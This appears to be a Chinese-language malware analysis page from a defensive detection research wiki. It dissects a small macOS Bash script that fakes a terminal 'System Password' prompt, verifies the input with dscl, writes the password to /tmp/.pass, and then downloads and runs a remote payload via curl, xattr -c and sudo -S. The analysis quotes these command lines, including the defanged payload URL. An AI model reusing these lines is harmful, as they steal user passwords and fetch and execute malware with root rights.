---
title: "[sample] MacStealer_TerminalDsclPwdLoop_d8740546（445字节终端死循环System Password假提示+dscl实时验密+sudo静默提权）"
category: 密码框诱导
platform: macOS
family: MacStealer-TerminalPwdPhish
sha256: d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2
archive_sha256: 901f07507b31405ca725fa8e015002a046cc0c80dc7178b349e3f3d10fe4955d
first_seen: 2025-2026
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\d874054687ce5bf9\\inner_extracted\\d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip"
attack_surface: ["macos_fake_sudo_terminal_prompt", "credential_harvest_and_stage_fetch"]
coercion_mechanisms: ["interactive_fake_sudo_password_loop", "live_dscl_credential_validation"]
evasion_techniques: ["xattr_quarantine_bypass", "sudo_stdin_privilege_escalation", "plaintext_tmp_credential_cache"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacStealer-TerminalPwdPhish]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] MacStealer_TerminalDsclPwdLoop_d8740546（445字节终端死循环System Password假提示+dscl实时验密+sudo静默提权）

> **一句话核心结论**：仅 445 字节的极简高危 Bash 脚本：完全放弃 GUI `osascript` 弹窗，改在终端内用 `while true` 死循环打印仿 `sudo` 提示 `System Password: `，实时调用 `dscl . -authonly` 校验用户输入直到正确，将明文密码写入 `/tmp/.pass` 后用 `sudo -S` 静默运行远端载荷 `putuartana[.]com/ftwo/update`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2` |
| 威胁家族 / 平台 | **MacStealer-TerminalPwdPhish** / macOS |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密]] |
| 归档内文件名 / 体积 | `d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh` / `445` 字节 |
| 载荷形态 / 签名链 | `Script/Text` / `无签名/脚本` (`id=N/A`) |
| 静态行为特征命中 | `dscl_pwd_verify, quarantine_bypass, remote_stage_fetch, sudo_stdin_privesc` |
| 本地样本实体路径 | [d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d874054687ce5bf9/inner_extracted/d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\d874054687ce5bf9\inner_extracted\d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh`) |

## 2. 实测逆向证据与攻击手法剖析

- **绕过 GUI 弹窗监控的 CLI 密码框诱骗**：传统仅监控 `osascript`/`AppKit` 弹窗的检测器对此脚本完全盲视——它在受害者已打开的 Terminal 中伪装系统口令提示，以 `dscl . -authonly "$username" "$password"` 确保密码 100% 真实后才跳出循环。
- **明文缓存与无缝 root 提权**：验密成功后将口令落盘 `/tmp/.pass`，随即下载 `hxxps://putuartana[.]com/ftwo/update`、清除隔离属性并以 `sudo -S` 无弹窗提权执行。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 445 字节脚本直接包含 `while true` + `dscl . -authonly` + `/tmp/.pass` + `sudo -S` 四件套 | **直接命中** |
| `HSDR` | 监测交互式 Shell 调用 `dscl . -authonly` 校验口令、写入 `/tmp/.pass` 及管道 `sudo -S` | **直接命中** |
| `3B-Agent` | 在上游网页诱导打开终端粘贴命令阶段即前置截断 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_terminal_fake_password_prompt`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`infinite_terminal_system_password_loop`, `live_dscl_password_verification`
- **对抗规避手法（`evasion_techniques`）**：`cli_prompt_evading_gui_dialog_monitors`, `plaintext_tmp_pass_cache`, `quarantine_bypass`, `sudo_stdin_privesc`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 445 字节明文 Bash 完整可读，凭证循环、xattr 清除与 sudo 管道都是显式命令字节，SG 可以完整覆盖。
- **落盘二进制精确校验**：`SHA-256 = d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d874054687ce5bf9/inner_extracted/d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：这个 445 字节的 Bash 脚本在终端里用 `while true` 反复输出仿 sudo 的 `System Password: ` 提示，并调用 `dscl . -authonly` 实时校验输入，直到用户输入正确为止；这属于交互式凭证诱骗，而不是静默投递。验密成功后，脚本把明文密码写入 `/tmp/.pass`，再用 `curl` 下载 `hxxps://putuartana[.]com/ftwo/update`，并以 `sudo -S` 结合 `xattr -c` 清除隔离属性后执行。由于远端载荷的字节不在 ground_truth 中，把它归属为某个具体窃密家族仍然只是外推。

**本地磁盘实测证据锚点**：
- 445 字节明文 Bash（magic `23212f62`），在 `while true` 中循环执行 `echo -n "System Password: "` 与 `read password`。
- 以 `dscl . -authonly "$username" "$password"` 实时验密，失败回显 `Incorrect password! Try again.`，成功后执行 `echo -n "$password" > /tmp/.pass`。
- 执行 `curl -o /tmp/update hxxps://putuartana[.]com/ftwo/update`，随后以 `echo "$password" | sudo -S xattr -c /tmp/update` 清除隔离属性，并执行 `chmod +x` 启动载荷。

**自查纠偏记录（较旧版报告修正项）**：
- 远端 `/tmp/update` 的内容不在 ground_truth 中，MD 冠名『MacStealer 窃密器』属于外推，实为内容未知的下载载荷。
- MD 的『假密码弹窗』应精确表述为终端行内仿 sudo 提示符，而非 GUI 模态密码框。
<!-- CLAUDE_AUDIT_END -->
